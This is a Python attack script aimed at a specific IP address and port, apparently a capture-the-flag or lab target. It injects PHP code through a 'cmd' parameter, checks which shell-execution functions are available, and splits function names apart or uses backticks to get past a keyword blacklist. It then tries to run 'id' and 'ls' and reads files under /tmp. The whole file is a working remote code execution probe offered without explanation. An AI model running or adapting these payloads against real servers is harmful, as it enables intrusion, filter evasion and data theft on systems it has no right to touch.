import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b.split(b"?>")[-1]
    note = "  <BLOCKED: blacklist>" if net.startswith(b"HACK") else ""
    print(f"[{label:26}] {net[:90]!r}{note}")

cases = [
  ("shell_exec exists",  "var_dump(function_exists('shell_ex'.'ec'))"),
  ("system exists",      "var_dump(function_exists('sy'.'stem'))"),
  ("popen exists",       "var_dump(function_exists('po'.'pen'))"),
  ("proc_open exists",   "var_dump(function_exists('proc_o'.'pen'))"),
  ("pcntl_exec exists",  "var_dump(function_exists('pcntl_ex'.'ec'))"),
  ("expect_popen exists","var_dump(function_exists('expect_po'.'pen'))"),
  ("assert exists",      "var_dump(function_exists('as'.'sert'))"),
  ("preg_replace exists","var_dump(function_exists('preg_re'.'place'))"),
  ("try system(id)",     "'sy'.'stem'('id')"),
  ("try popen(id)",      "'po'.'pen'('id','r')"),
  ("strlen(`ls`)",       "var_dump(strlen(`ls`))"),
  ("CONTROL glob read",  "var_dump(file_get_contents(glob('/tmp/*')[0]))"),
]
print("--- exec family / capabilities ---")
for label, php in cases:
    run(label, php+"?>x")
